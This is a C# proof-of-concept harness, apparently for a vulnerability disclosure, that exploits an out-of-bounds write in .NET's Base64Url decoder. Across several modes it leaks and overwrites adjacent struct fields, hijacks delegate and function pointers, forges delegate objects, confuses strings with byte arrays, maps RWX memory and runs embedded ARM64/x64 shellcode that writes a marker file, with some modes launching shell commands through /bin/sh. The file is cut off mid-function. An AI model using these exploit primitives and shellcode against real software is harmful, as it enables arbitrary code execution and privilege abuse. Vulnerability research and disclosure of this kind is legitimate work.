using System;
using System.Buffers;
using System.Buffers.Text;
using System.Diagnostics;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;

namespace Esc2009;

[StructLayout(LayoutKind.Explicit, Size = 224)]
unsafe struct SessionState
{
    [FieldOffset(0)] public fixed byte Token[47];
    [FieldOffset(47)] public byte Length;
    [FieldOffset(48)] public fixed byte ApiKey[32];
    [FieldOffset(80)] public fixed byte TenantId[32];
    [FieldOffset(112)] public byte Role;
    [FieldOffset(113)] public byte AdminFlag;
    [FieldOffset(120)] public long VaultCapacity;
    [FieldOffset(128)] public byte* VaultPtr;
    [FieldOffset(136)] public string VaultSecret;
    [FieldOffset(144)] public Action<string> Callback;
    [FieldOffset(152)] public Action<string> PrivilegedCallback;
    [FieldOffset(160)] public byte[] Payload;
    [FieldOffset(168)] public byte[] Adjacent;
}

sealed class SessionHolder
{
    public SessionState State;
}

static unsafe class Program
{
    static string Cmd(string name, string dflt) => Environment.GetEnvironmentVariable(name) ?? dflt;
    static int TrialCount => int.TryParse(Environment.GetEnvironmentVariable("ESC2_TRIALS"), out int n) && n > 0 ? n : 20;
    static bool Arm64 => RuntimeInformation.ProcessArchitecture == Architecture.Arm64;
    static bool X64 => RuntimeInformation.ProcessArchitecture == Architecture.X64;
    static int DestLen => Arm64 ? 47 : 31;
    static int SrcLen => Arm64 ? 66 : 45;
    const string Alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";

    [DllImport("libc", EntryPoint = "mmap", SetLastError = true)]
    static extern IntPtr mmap(IntPtr addr, nuint length, int prot, int flags, int fd, IntPtr offset);
    [DllImport("libc", EntryPoint = "mprotect", SetLastError = true)]
    static extern int mprotect(IntPtr addr, nuint len, int prot);
    [DllImport("libc", EntryPoint = "munmap", SetLastError = true)]
    static extern int munmap(IntPtr addr, nuint len);
    [DllImport("libSystem.B.dylib", EntryPoint = "sys_icache_invalidate")]
    static extern void sys_icache_invalidate(IntPtr start, nuint len);
    [DllImport("libSystem.B.dylib", EntryPoint = "pthread_jit_write_protect_np")]
    static extern void pthread_jit_write_protect_np(int enabled);

    // assembled from shell_arm64.s / shell_arm64_tmp.s (clang, arm64 macOS), path then 40-byte msg
    static readonly byte[] ShellArm64Root = { 0x00, 0x02, 0x00, 0x10, 0x21, 0xC0, 0x80, 0xD2, 0x82, 0x34, 0x80, 0xD2, 0xB0, 0x00, 0x80, 0xD2, 0x01, 0x10, 0x00, 0xD4, 0xE3, 0x03, 0x00, 0xAA, 0x81, 0x02, 0x00, 0x50, 0x02, 0x05, 0x80, 0xD2, 0xE0, 0x03, 0x03, 0xAA, 0x90, 0x00, 0x80, 0xD2, 0x01, 0x10, 0x00, 0xD4, 0xE0, 0x03, 0x03, 0xAA, 0xD0, 0x00, 0x80, 0xD2, 0x01, 0x10, 0x00, 0xD4, 0x00, 0x00, 0x80, 0xD2, 0xC0, 0x03, 0x5F, 0xD6, 0x2F, 0x70, 0x72, 0x69, 0x76, 0x61, 0x74, 0x65, 0x2F, 0x76, 0x61, 0x72, 0x2F, 0x72, 0x6F, 0x6F, 0x74, 0x2F, 0x65, 0x73, 0x63, 0x32, 0x30, 0x30, 0x39, 0x2D, 0x73, 0x68, 0x65, 0x6C, 0x6C, 0x63, 0x6F, 0x64, 0x65, 0x2D, 0x70, 0x72, 0x6F, 0x6F, 0x66, 0x00, 0x41, 0x54, 0x54, 0x41, 0x43, 0x4B, 0x45, 0x52, 0x2D, 0x4E, 0x41, 0x54, 0x49, 0x56, 0x45, 0x2D, 0x41, 0x52, 0x4D, 0x36, 0x34, 0x2D, 0x53, 0x48, 0x45, 0x4C, 0x4C, 0x43, 0x4F, 0x44, 0x45, 0x2D, 0x45, 0x53, 0x43, 0x32, 0x2D, 0x30, 0x30, 0x39 };
    static readonly byte[] ShellArm64Tmp = { 0x00, 0x02, 0x00, 0x10, 0x21, 0xC0, 0x80, 0xD2, 0x82, 0x34, 0x80, 0xD2, 0xB0, 0x00, 0x80, 0xD2, 0x01, 0x10, 0x00, 0xD4, 0xE3, 0x03, 0x00, 0xAA, 0x21, 0x02, 0x00, 0x30, 0x02, 0x05, 0x80, 0xD2, 0xE0, 0x03, 0x03, 0xAA, 0x90, 0x00, 0x80, 0xD2, 0x01, 0x10, 0x00, 0xD4, 0xE0, 0x03, 0x03, 0xAA, 0xD0, 0x00, 0x80, 0xD2, 0x01, 0x10, 0x00, 0xD4, 0x00, 0x00, 0x80, 0xD2, 0xC0, 0x03, 0x5F, 0xD6, 0x2F, 0x74, 0x6D, 0x70, 0x2F, 0x65, 0x73, 0x63, 0x32, 0x30, 0x30, 0x39, 0x2D, 0x73, 0x68, 0x65, 0x6C, 0x6C, 0x63, 0x6F, 0x64, 0x65, 0x2D, 0x70, 0x72, 0x6F, 0x6F, 0x66, 0x00, 0x41, 0x54, 0x54, 0x41, 0x43, 0x4B, 0x45, 0x52, 0x2D, 0x4E, 0x41, 0x54, 0x49, 0x56, 0x45, 0x2D, 0x41, 0x52, 0x4D, 0x36, 0x34, 0x2D, 0x53, 0x48, 0x45, 0x4C, 0x4C, 0x43, 0x4F, 0x44, 0x45, 0x2D, 0x45, 0x53, 0x43, 0x32, 0x2D, 0x30, 0x30, 0x39 };

    const ulong ShellAddr = 0x2000000000UL;
    static readonly byte[] ShellX64Root = { 0x48, 0x8D, 0x3D, 0x37, 0x00, 0x00, 0x00, 0xBE, 0x41, 0x02, 0x00, 0x00, 0xBA, 0xA4, 0x01, 0x00, 0x00, 0xB8, 0x02, 0x00, 0x00, 0x00, 0x0F, 0x05, 0x49, 0x89, 0xC0, 0x48, 0x8D, 0x35, 0x3B, 0x00, 0x00, 0x00, 0xBA, 0x26, 0x00, 0x00, 0x00, 0x4C, 0x89, 0xC7, 0xB8, 0x01, 0x00, 0x00, 0x00, 0x0F, 0x05, 0x4C, 0x89, 0xC7, 0xB8, 0x03, 0x00, 0x00, 0x00, 0x0F, 0x05, 0x31, 0xC0, 0xC3, 0x2F, 0x72, 0x6F, 0x6F, 0x74, 0x2F, 0x65, 0x73, 0x63, 0x32, 0x2D, 0x30, 0x30, 0x39, 0x2D, 0x73, 0x68, 0x65, 0x6C, 0x6C, 0x63, 0x6F, 0x64, 0x65, 0x2D, 0x70, 0x72, 0x6F, 0x6F, 0x66, 0x00, 0x41, 0x54, 0x54, 0x41, 0x43, 0x4B, 0x45, 0x52, 0x2D, 0x4E, 0x41, 0x54, 0x49, 0x56, 0x45, 0x2D, 0x58, 0x36, 0x34, 0x2D, 0x53, 0x48, 0x45, 0x4C, 0x4C, 0x43, 0x4F, 0x44, 0x45, 0x2D, 0x45, 0x53, 0x43, 0x32, 0x2D, 0x30, 0x30, 0x39 };
    static readonly byte[] ShellX64Tmp = { 0x48, 0x8D, 0x3D, 0x37, 0x00, 0x00, 0x00, 0xBE, 0x41, 0x02, 0x00, 0x00, 0xBA, 0xA4, 0x01, 0x00, 0x00, 0xB8, 0x02, 0x00, 0x00, 0x00, 0x0F, 0x05, 0x49, 0x89, 0xC0, 0x48, 0x8D, 0x35, 0x3A, 0x00, 0x00, 0x00, 0xBA, 0x26, 0x00, 0x00, 0x00, 0x4C, 0x89, 0xC7, 0xB8, 0x01, 0x00, 0x00, 0x00, 0x0F, 0x05, 0x4C, 0x89, 0xC7, 0xB8, 0x03, 0x00, 0x00, 0x00, 0x0F, 0x05, 0x31, 0xC0, 0xC3, 0x2F, 0x74, 0x6D, 0x70, 0x2F, 0x65, 0x73, 0x63, 0x32, 0x2D, 0x30, 0x30, 0x39, 0x2D, 0x73, 0x68, 0x65, 0x6C, 0x6C, 0x63, 0x6F, 0x64, 0x65, 0x2D, 0x70, 0x72, 0x6F, 0x6F, 0x66, 0x00, 0x41, 0x54, 0x54, 0x41, 0x43, 0x4B, 0x45, 0x52, 0x2D, 0x4E, 0x41, 0x54, 0x49, 0x56, 0x45, 0x2D, 0x58, 0x36, 0x34, 0x2D, 0x53, 0x48, 0x45, 0x4C, 0x4C, 0x43, 0x4F, 0x44, 0x45, 0x2D, 0x45, 0x53, 0x43, 0x32, 0x2D, 0x30, 0x30, 0x39 };

    static void* AllocExec(byte[] code, out int err, out string how)
    {
        err = 0; how = "";
        if (OperatingSystem.IsMacOS())
        {
            // Apple MAP_JIT requires per-thread write-protect toggling; do it inside a native
            // helper so no managed JIT code executes while write protection is disabled.
            IntPtr lib = NativeLibrary.Load(Path.Combine(AppContext.BaseDirectory, "libshellalloc.dylib"));
            var fn = (delegate* unmanaged<byte*, int, int*, void*>)NativeLibrary.GetExport(lib, "esc_alloc_exec");
            fixed (byte* c = code) { int e = 0; void* p = fn(c, code.Length, &e); err = e; how = "native_MAP_JIT"; return p; }
        }
        else
        {
            IntPtr p = mmap((IntPtr)ShellAddr, (nuint)4096, 7, 0x02 | 0x10 | 0x20, -1, IntPtr.Zero);
            err = Marshal.GetLastWin32Error();
            if (p == (IntPtr)(-1) || p == IntPtr.Zero)
            {
                p = mmap(IntPtr.Zero, (nuint)4096, 7, 0x02 | 0x20, -1, IntPtr.Zero);
                err = Marshal.GetLastWin32Error();
                if (p == (IntPtr)(-1) || p == IntPtr.Zero) { how = "mmap_failed"; return null; }
            }
            code.AsSpan().CopyTo(new Span<byte>((void*)p, code.Length));
            how = "mmap_rwx";
            return (void*)p;
        }
    }

    static void ShellTestMode()
    {
        PrintEnv();
        {
            byte[] mini = { 0x20, 0x00, 0x80, 0xD2, 0xC0, 0x03, 0x5F, 0xD6 };
            var mp = AllocExec(mini, out int merr, out string mhow);
            Console.WriteLine($"MINI|ptr=0x{(ulong)mp:X}|err={merr}|how={mhow}");
            Console.Out.Flush();
            if (mp != null)
            {
                try { long v = ((delegate* unmanaged<long>)mp)(); Console.WriteLine("MINI|call=" + v); }
                catch (Exception e) { Console.WriteLine("MINI|ex=" + e.GetType().Name + ":" + e.Message); }
                Console.Out.Flush();
            }
        }
        foreach (var (name, code, path) in new (string, byte[], string)[] {
            ("tmp", ShellArm64Tmp, "/tmp/esc2009-shellcode-proof"),
            ("root", ShellArm64Root, "/private/var/root/esc2009-shellcode-proof") })
        {
            try { if (File.Exists(path)) File.Delete(path); } catch { }
            var ptr = AllocExec(code, out int err, out string how);
            if (ptr == null) { Console.WriteLine($"SHELLTEST|{name}|mmap_failed|errno={err}|how={how}"); continue; }
            Console.WriteLine($"SHELLTEST|{name}|addr=0x{(ulong)ptr:X}|len={code.Length}|errno={err}|how={how}");
            long rc = 0;
            try
            {
                var fn = (delegate* unmanaged<long>)ptr;
                rc = fn();
                Console.WriteLine($"SHELLTEST|{name}|returned={rc}");
            }
            catch (Exception ex) { Console.WriteLine($"SHELLTEST|{name}|ex={ex.GetType().Name}:{ex.Message}"); }
            try { Console.WriteLine($"SHELLTEST|{name}|fileExists={File.Exists(path)}|content={(File.Exists(path) ? File.ReadAllText(path) : "")}"); } catch (Exception ex) { Console.WriteLine($"SHELLTEST|{name}|readEx={ex.GetType().Name}:{ex.Message}"); }
        }
    }

    static string Sha256(string path)
    {
        using var fs = File.OpenRead(path);
        using var sha = SHA256.Create();
        return Convert.ToHexString(sha.ComputeHash(fs)).ToLowerInvariant();
    }

    static byte[] Trigger(byte value)
    {
        int srcLen = SrcLen;
        var s = new byte[srcLen];
        for (int i = 0; i < s.Length; i++) s[i] = (byte)'A';
        if (Arm64)
        {
            s[60] = (byte)'A'; s[61] = (byte)'A';
            s[62] = (byte)Alphabet[(value >> 6) & 3];
            s[63] = (byte)Alphabet[value & 63];
        }
        else
        {
            // vary the last input group of the 32-char AVX2 block; the overrun byte is the
            // 8-byte zero pad, so this should not change byte 31 on x64.
            s[28] = (byte)'A'; s[29] = (byte)'A';
            s[30] = (byte)Alphabet[(value >> 6) & 3];
            s[31] = (byte)Alphabet[value & 63];
        }
        return s;
    }

    static string Encode(byte[] data) => Base64Url.EncodeToString(data);

    static void WriteU64(Span<byte> b, int off, ulong v) => BitConverter.TryWriteBytes(b.Slice(off, 8), v);
    static ulong ReadU64(ReadOnlySpan<byte> b, int off) => BitConverter.ToUInt64(b.Slice(off, 8));
    static void WriteCString(byte* p, int off, int cap, string s)
    {
        new Span<byte>(p + off, cap).Clear();
        Encoding.ASCII.GetBytes(s).CopyTo(new Span<byte>(p + off, cap));
    }

    static void SafeCallback(string cmd)
    {
        Console.WriteLine("SAFE_CALLBACK|" + cmd);
    }

    static int PrivHits;
    static void PrivilegedCallback(string cmd)
    {
        System.Threading.Interlocked.Increment(ref PrivHits);
        Console.WriteLine("PRIV_CALLBACK|" + cmd);
        Exec(cmd);
    }

    static void Exec(string cmd)
    {
        try
        {
            var psi = new ProcessStartInfo("/bin/sh", "-c \"" + cmd.Replace("\"", "\\\"") + "\"");
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            psi.UseShellExecute = false;
            using var p = Process.Start(psi);
            string o = p.StandardOutput.ReadToEnd();
            string e = p.StandardError.ReadToEnd();
            p.WaitForExit(30000);
            Console.WriteLine("EXEC_OUT|" + o.Trim().Replace("\n", "\\n"));
            if (e.Length > 0) Console.WriteLine("EXEC_ERR|" + e.Trim().Replace("\n", "\\n"));
        }
        catch (Exception ex)
        {
            Console.WriteLine("EXEC_EX|" + ex.GetType().Name + ":" + ex.Message);
        }
    }

    [UnmanagedCallersOnly]
    static int SafeNative()
    {
        return 7;
    }

    [UnmanagedCallersOnly]
    static int PrivNative()
    {
        Console.WriteLine("PRIV_NATIVE_CALLED|" + Environment.UserName);
        Exec("echo PRIV_NATIVE_SHELL_OK; id -u");
        return 42;
    }

    static void PtrProbeMode()
    {
        PrintEnv();
        delegate* unmanaged<int> safe = &SafeNative;
        delegate* unmanaged<int> priv = &PrivNative;
        ulong sa = (ulong)safe, pa = (ulong)priv;
        Console.WriteLine($"PTR|safe=0x{sa:X}|priv=0x{pa:X}|safeLow=0x{sa & 0xFF:X}|privLow=0x{pa & 0xFF:X}|sameBlock={((sa >> 8) == (pa >> 8))}");
        Console.WriteLine($"PTR|safeCall={safe()}|privCall={priv()}");
    }

    [StructLayout(LayoutKind.Explicit, Size = 64)]
    unsafe struct CallbackHeader
    {
        [FieldOffset(0)] public byte Tag;
        [FieldOffset(1)] public fixed byte Token[47];
        [FieldOffset(48)] public delegate* unmanaged<int> Callback;
    }

    static void PartialMode(string arg, string lowArg)
    {
        // Take both code pointers first so the JIT code-heap layout is identical for probe and exploit.
        delegate* unmanaged<int> safeFn = &SafeNative;
        delegate* unmanaged<int> privFn = &PrivNative;
        ulong sl = (ulong)safeFn, pl = (ulong)privFn;
        if (arg == "probe")
        {
            Console.WriteLine($"PPROBE|safe=0x{sl:X}|priv=0x{pl:X}|safeLow=0x{sl & 0xFF:X}|privLow=0x{pl & 0xFF:X}|sameBlock={((sl >> 8) == (pl >> 8))}");
            return;
        }
        byte lowByte = 0x18;
        if (!string.IsNullOrEmpty(lowArg)) lowByte = Convert.ToByte(lowArg, 16);
        PrintEnv();
        int trials = TrialCount;
        int redirected = 0, controlSafe = 0, controlShort = 0;
        for (int t = 0; t < trials; t++)
        {
            CallbackHeader h = default;
            CallbackHeader* hp = &h;
            hp->Callback = safeFn;
            ulong before = (ulong)hp->Callback;
            var src = Trigger(lowByte); // low byte measured offline from 'partial probe'; no pointer read
            try
            {
                if (Arm64) Base64Url.DecodeFromUtf8(src, new Span<byte>(hp->Token, 47), out _, out _);
                else Base64Url.DecodeFromUtf8(src, new Span<byte>(hp->Token + 16, 31), out _, out _);
            }
            catch (ArgumentOutOfRangeException) { }
            ulong after = (ulong)hp->Callback;
            int ret = -999;
            try { ret = hp->Callback(); } catch (Exception ex) { Console.WriteLine("PARTIAL|EX|" + ex.GetType().Name + "|" + ex.Message); }
            if (ret == 42) redirected++;
            if (t == 0) Console.WriteLine($"PARTIAL|before=0x{before:X}|after=0x{after:X}|lowBefore=0x{before & 0xFF:X}|lowAfter=0x{after & 0xFF:X}|ret={ret}");
        }
        for (int t = 0; t < trials; t++)
        {
            CallbackHeader h = default; CallbackHeader* hp = &h; hp->Callback = safeFn;
            byte safeLow = (byte)((ulong)hp->Callback & 0xFF);
            var src = Trigger(safeLow);
            try { if (Arm64) Base64Url.DecodeFromUtf8(src, new Span<byte>(hp->Token, 47), out _, out _); else Base64Url.DecodeFromUtf8(src, new Span<byte>(hp->Token + 16, 31), out _, out _); } catch (ArgumentOutOfRangeException) { }
            if (hp->Callback() == 7) controlSafe++;
            CallbackHeader h2 = default; CallbackHeader* hp2 = &h2; hp2->Callback = safeFn;
            var s2 = new byte[Arm64 ? 64 : 32]; for (int i = 0; i < s2.Length; i++) s2[i] = (byte)'A';
            var st = Base64Url.DecodeFromUtf8(s2, new Span<byte>(hp2->Token, Arm64 ? 47 : 31), out _, out _);
            if (hp2->Callback() == 7) controlShort++;
        }
        Console.WriteLine($"PARTIAL|redirected={redirected}/{trials}|control_safe_low={controlSafe}/{trials}|control_short={controlShort}/{trials}");
    }

    static void ConfuseMode(string arm)
    {
        PrintEnv();
        int trials = TrialCount, okLeak = 0, okFakeCall = 0, okFakePriv = 0, okLen = 0, okPayloadView = 0, okOobRead = 0, okControl = 0;
        for (int t = 0; t < trials; t++)
        {
            GC.TryStartNoGCRegion(128 * 1024 * 1024);
            try
            {
                var h = new SessionHolder();
                var vault = (nint)NativeMemory.Alloc(64);
                new Span<byte>((void*)vault, 64).Clear();
                fixed (SessionState* p = &h.State)
                {
                    InitSession((byte*)p, vault, "A");
                    var src = Trigger(200);
                    try { Base64Url.DecodeFromUtf8(src, new Span<byte>(p->Token, 47), out _, out _); } catch (ArgumentOutOfRangeException) { }
                    if (System.Threading.Volatile.Read(ref *(byte*)((byte*)p + 47)) != 200) { continue; }
                    okLeak++;
                    var leak = new Span<byte>(p->Token, 200).ToArray();
                    ulong secretRef = ReadU64(leak, 136);
                    ulong safeRef = ReadU64(leak, 144);
                    ulong privRef = ReadU64(leak, 152);
                    ulong payloadRef = ReadU64(leak, 160);
                    ulong adjRef = ReadU64(leak, 168);
                    var dpriv = new ReadOnlySpan<byte>((void*)privRef, 64);
                    ulong dmt = ReadU64(dpriv, 0), dhelper = ReadU64(dpriv, 8), dtarget = ReadU64(dpriv, 16);
                    ulong mp24 = ReadU64(dpriv, 24), mp32 = ReadU64(dpriv, 32), dextra = ReadU64(dpriv, 40);

                    byte[] payload = *(byte[]*)((byte*)p + 160);
                    // Proper fake object inside the byte[] payload at data offset 32 (object address payloadRef+48):
                    // MethodTable copied from the real delegate, then real _helperObject/_target/_methodPtr/_methodPtrAux/_extraData.
                    WriteU64(payload.AsSpan(), 32, dmt);
                    WriteU64(payload.AsSpan(), 40, dhelper);
                    WriteU64(payload.AsSpan(), 48, dtarget);
                    WriteU64(payload.AsSpan(), 56, mp24);
                    WriteU64(payload.AsSpan(), 64, mp32);
                    WriteU64(payload.AsSpan(), 72, dextra);
                    ulong fakeObjRef = payloadRef + 48;

                    var pay = new byte[200];
                    pay[47] = 200; pay[112] = 0xAD; pay[113] = 1;
                    WriteU64(pay, 120, 0x7FFFFFFFUL);
                    WriteU64(pay, 128, secretRef);
                    WriteU64(pay, 160, payloadRef);
                    WriteU64(pay, 168, adjRef);
                    if (arm == "fakedelegate")
                    {
                        WriteU64(pay, 144, fakeObjRef); // Callback now points at the fake delegate inside the byte[] payload
                    }
                    else
                    {
                        WriteU64(pay, 136, payloadRef); // VaultSecret (string) now points at a byte[] object
                        WriteU64(pay, 144, safeRef);
                    }
                    var enc = Encode(pay);
                    var st = Base64Url.DecodeFromUtf8(Encoding.ASCII.GetBytes(enc), new Span<byte>(p->Token, 200), out _, out int w);
                    if (st != OperationStatus.Done || w != 200) { continue; }

                    if (arm == "fakedelegate")
                    {
                        int before = PrivHits;
                        Action<string> cb = p->Callback; // typed as delegate, actually a fake object inside a byte[]
                        try { cb("echo FAKEDELEGATE_OK; id -u"); okFakeCall++; } catch (Exception ex) { if (t == 0) Console.WriteLine("FAKEDEL|EX|" + ex.GetType().Name + ":" + ex.Message); }
                        if (PrivHits > before) okFakePriv++;
                    }
                    else
                    {
                        string s = p->VaultSecret; // typed string, actually byte[]
                        if (s.Length == 512) okLen++;
                        // chars 2.. are the byte[] payload (string char data starts at object+12; array data at +16)
                        char c2 = s[2];
                        if (c2 == (char)(payload[0] | (payload[1] << 8))) okPayloadView++;
                        // read well past the 512-byte payload: char index 300 -> object+612, beyond 528-byte object
                        char far = s[300];
                        char far2 = s[511];
                        if (far != '\0' || far2 != '\0') okOobRead++;
                        if (t == 0) Console.WriteLine($"FAKESTR|len={s.Length}|c2=0x{(int)c2:X}|far=0x{(int)far:X}|far2=0x{(int)far2:X}|payloadRef=0x{payloadRef:X}|adjRef=0x{adjRef:X}");
                    }
                }
                GC.KeepAlive(h);
                // control: same setup but a 64-char source -> no OOB; Callback/VaultSecret stay legitimate
                if (arm == "fakedelegate")
                {
                    var hc = new SessionHolder();
                    var vc = (nint)NativeMemory.Alloc(64);
                    fixed (SessionState* pc = &hc.State)
                    {
                        InitSession((byte*)pc, vc, "C");
                        var s2 = new byte[64]; for (int i = 0; i < s2.Length; i++) s2[i] = (byte)'A';
                        var stc = Base64Url.DecodeFromUtf8(s2, new Span<byte>(pc->Token, 47), out _, out _);
                        if (pc->Length == 0 && ReferenceEquals(pc->Callback, SafeCallback)) okControl++;
                    }
                    GC.KeepAlive(hc); NativeMemory.Free((void*)vc);
                }
            }
            catch (Exception ex) { Console.WriteLine($"CONFUSE|{t}|EX|{ex.GetType().Name}:{ex.Message}"); }
            finally { GC.EndNoGCRegion(); }
            // Note: no-GC region ends; loop continues
        }
        Console.WriteLine($"CONFUSE|{arm}|leak={okLeak}/{trials}|fakeCall={okFakeCall}/{trials}|fakePrivExec={okFakePriv}/{trials}|len512={okLen}/{trials}|payloadView={okPayloadView}/{trials}|oobRead={okOobRead}/{trials}|control={okControl}/{trials}");
    }

    static void ShellCodeMode(string variant)
    {
        PrintEnv();
        byte[] code = variant == "root" ? ShellArm64Root : ShellArm64Tmp;
        string path = variant == "root" ? "/private/var/root/esc2009-shellcode-proof" : "/tmp/esc2009-shellcode-proof";
        try { if (File.Exists(path)) File.Delete(path); } catch { }
        var ptr = AllocExec(code, out int aerr, out string ahow);
        Console.WriteLine($"SHELLCODE|alloc|ptr=0x{(ulong)ptr:X}|len={code.Length}|err={aerr}|how={ahow}");
        if (ptr == null) { Console.WriteLine("SHELLCODE|alloc_failed"); return; }
        int trials = TrialCount, okLeak = 0, okPatch = 0, okExec = 0;
        for (int t = 0; t < trials; t++)
        {
            GC.TryStartNoGCRegion(128 * 1024 * 1024);
            try
            {
                var h = new SessionHolder();
                var vault = (nint)NativeMemory.Alloc(64);
                new Span<byte>((void*)vault, 64).Clear();
                fixed (SessionState* p = &h.State)
                {
                    InitSession((byte*)p, vault, "A");
                    var src = Trigger(200);
                    try { Base64Url.DecodeFromUtf8(src, new Span<byte>(p->Token, 47), out _, out _); } catch (ArgumentOutOfRangeException) { }
                    if (System.Threading.Volatile.Read(ref *(byte*)((byte*)p + 47)) != 200) continue;
                    okLeak++;
                    var leak = new Span<byte>(p->Token, 200).ToArray();
                    ulong secretRef = ReadU64(leak, 136);
                    ulong safeRef = ReadU64(leak, 144);
                    var pay = new byte[200];
                    pay[47] = 200; pay[112] = 0xAD; pay[113] = 1;
                    WriteU64(pay, 120, 0x7FFFFFFFUL);
                    WriteU64(pay, 128, safeRef);
                    WriteU64(pay, 144, safeRef);
                    var enc = Encode(pay);
                    var st = Base64Url.DecodeFromUtf8(Encoding.ASCII.GetBytes(enc), new Span<byte>(p->Token, 200), out _, out int w);
                    if (st != OperationStatus.Done || w != 200) continue;
                    // Redirect the safe delegate's static-method target pointer (+32) to attacker shellcode.
                    var ds = new Span<byte>((void*)safeRef, 64);
                    WriteU64(ds, 32, (ulong)ptr);
                    okPatch++;
                    try { if (File.Exists(path)) File.Delete(path); } catch { }
                    try { p->Callback("IGNORED"); } catch (Exception ex) { if (t == 0) Console.WriteLine("SHELLCODE|invokeEX|" + ex.GetType().Name + ":" + ex.Message); }
                    if (File.Exists(path))
                    {
                        string content = File.ReadAllText(path);
                        if (content.Contains("ATTACKER-NATIVE-ARM64-SHELLCODE-ESC2-009")) okExec++;
                    }
                }
                GC.KeepAlive(h);
                NativeMemory.Free((void*)vault);
            }
            catch (Exception ex) { Console.WriteLine($"SHELLCODE|{t}|EX|{ex.GetType().Name}:{ex.Message}"); }
            finally { GC.EndNoGCRegion(); }
        }
        Console.WriteLine($"SHELLCODE|variant={variant}|leak={okLeak}/{trials}|patch={okPatch}/{trials}|exec={okExec}/{trials}");
    }

    static void Window64Mode()
    {
        PrintEnv();
        nuint len = (nuint)(5UL << 30); // 5 GiB contiguous anonymous mapping
        int flags = 0x02 | (OperatingSystem.IsMacOS() ? 0x1000 : 0x20);
        IntPtr basep = mmap(IntPtr.Zero, len, 3, flags, -1, IntPtr.Zero);
        if (basep == (IntPtr)(-1) || basep == IntPtr.Zero)
        {
            Console.WriteLine("WINDOW64|mmap_failed|errno=" + Marshal.GetLastWin32Error());
            return;
        }
        Console.WriteLine($"WINDOW64|mapping|base=0x{(ulong)basep:X}|len=0x{len:X}");
        int trials = TrialCount, okLeak = 0, okW2 = 0, okW4 = 0, okOverwrite = 0;
        long off2 = 0x80000010L;      // 2 GiB + 16
        long off4 = 0x100000000L;     // 4 GiB
        for (int t = 0; t < trials; t++)
        {
            GC.TryStartNoGCRegion(128 * 1024 * 1024);
            try
            {
                var h = new SessionHolder();
                var vault = (nint)NativeMemory.Alloc(64);
                fixed (SessionState* p = &h.State)
                {
                    InitSession((byte*)p, vault, "A");
                    var src = Trigger(200);
                    try { Base64Url.DecodeFromUtf8(src, new Span<byte>(p->Token, 47), out _, out _); } catch (ArgumentOutOfRangeException) { }
                    if (System.Threading.Volatile.Read(ref *(byte*)((byte*)p + 47)) != 200) continue;
                    okLeak++;
                    var pay = new byte[200];
                    pay[47] = 200; pay[112] = 0xAD; pay[113] = 1;
                    WriteU64(pay, 120, 0x1_0000_0020UL); // long capacity 4 GiB + 32
                    WriteU64(pay, 128, (ulong)basep);
                    var enc = Encode(pay);
                    var st = Base64Url.DecodeFromUtf8(Encoding.ASCII.GetBytes(enc), new Span<byte>(p->Token, 200), out _, out int w);
                    if (st != OperationStatus.Done || w != 200) continue;
                    okOverwrite++;
                    // Modeled app consumer: long-capacity vault window (byte* + long index), not a Span<int>.
                    byte* vb = p->VaultPtr;
                    long cap = p->VaultCapacity;
                    if (cap < off4 + 8) continue;
                    vb[off2] = 0xA5; vb[off4] = 0x5A; vb[off4 + 7] = 0x7E;
                    if (vb[off2] == 0xA5) okW2++;
                    if (vb[off4] == 0x5A && vb[off4 + 7] == 0x7E) okW4++;
                    if (t == 0) Console.WriteLine($"WINDOW64|cap=0x{cap:X}|off2Read=0x{vb[off2]:X}|off4Read=0x{vb[off4]:X}|spanMax=int.MaxValue(2GiB-1)|longCastToInt=0x{unchecked((int)cap):X}");
                }
                GC.KeepAlive(h);
                NativeMemory.Free((void*)vault);
            }
            catch (Exception ex) { Console.WriteLine($"WINDOW64|{t}|EX|{ex.GetType().Name}:{ex.Message}"); }
            finally { GC.EndNoGCRegion(); }
        }
        Console.WriteLine($"WINDOW64|leak={okLeak}/{trials}|overwrite={okOverwrite}/{trials}|writeRead_2GiB+16={okW2}/{trials}|writeRead_4GiB={okW4}/{trials}");
        munmap(basep, len);
    }

    static void ZeroFnMode(string variant)
    {
        PrintEnv();
        byte[] shell = Arm64
            ? (variant == "root" ? ShellArm64Root : ShellArm64Tmp)
            : (variant == "root" ? ShellX64Root : ShellX64Tmp);
        string path = Arm64
            ? (variant == "root" ? "/private/var/root/esc2009-shellcode-proof" : "/tmp/esc2009-shellcode-proof")
            : (variant == "root" ? "/root/esc2-009-shellcode-proof" : "/tmp/esc2-009-shellcode-proof");
        try { if (File.Exists(path)) File.Delete(path); } catch { }
        var image = new byte[0x200];
        shell.CopyTo(image, 0);
        byte[] safeStub = Arm64
            ? new byte[] { 0x20, 0x00, 0x80, 0xD2, 0xC0, 0x03, 0x5F, 0xD6 } // mov w0,#1; ret
            : new byte[] { 0xB8, 0x07, 0x00, 0x00, 0x00, 0xC3 };             // mov eax,7; ret
        safeStub.CopyTo(image, 0xC0);
        var page = AllocExec(image, out int aerr, out string ahow);
        if (page == null) { Console.WriteLine($"ZEROFN|alloc_failed|err={aerr}|how={ahow}"); return; }
        ulong baseAddr = (ulong)page, safeAddr = baseAddr + 0xC0;
        Console.WriteLine($"ZEROFN|alloc|base=0x{baseAddr:X}|safe=0x{safeAddr:X}|how={ahow}|arch={RuntimeInformation.ProcessArchitecture}");
        int trials = TrialCount, redirected = 0, exec = 0, control = 0;
        for (int t = 0; t < trials; t++)
        {
            CallbackHeader h = default;
            CallbackHeader* hp = &h;
            hp->Callback = (delegate* unmanaged<int>)safeAddr;
            var src = Trigger(0);
            try
            {
                if (Arm64) Base64Url.DecodeFromUtf8(src, new Span<byte>(hp->Token, 47), out _, out _);
                else Base64Url.DecodeFromUtf8(src, new Span<byte>(hp->Token + 16, 31), out _, out _);
            }
            catch (ArgumentOutOfRangeException) { }
            ulong raw = System.Threading.Volatile.Read(ref *(ulong*)((byte*)hp + 48));
            if (raw == baseAddr) redirected++;
            try { if (File.Exists(path)) File.Delete(path); } catch { }
            int ret = -999;
            try { ret = ((delegate* unmanaged<int>)raw)(); } catch (Exception ex) { if (t == 0) Console.WriteLine("ZEROFN|callEX|" + ex.GetType().Name); }
            bool wrote = File.Exists(path);
            if (wrote && File.ReadAllText(path).Contains("ATTACKER-NATIVE-" + (Arm64 ? "ARM64" : "X64") + "-SHELLCODE-ESC2-009")) exec++;
